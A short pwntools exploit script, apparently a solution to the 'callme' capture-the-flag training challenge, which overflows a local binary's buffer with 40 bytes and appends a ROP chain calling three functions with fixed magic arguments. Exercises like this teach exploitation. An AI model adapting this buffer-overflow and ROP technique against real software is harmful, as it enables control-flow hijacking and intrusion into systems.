from pwn import *

context.binary = elf = ELF('./callme')
context.log_level = 'debug'

rop = ROP(elf)
rop.callme_one(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
rop.callme_two(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)
rop.callme_three(0xdeadbeefdeadbeef, 0xcafebabecafebabe, 0xd00df00dd00df00d)

payload = b'A' * 40 + rop.chain()

p = process()
p.clean()
p.sendline(payload)
p.interactive()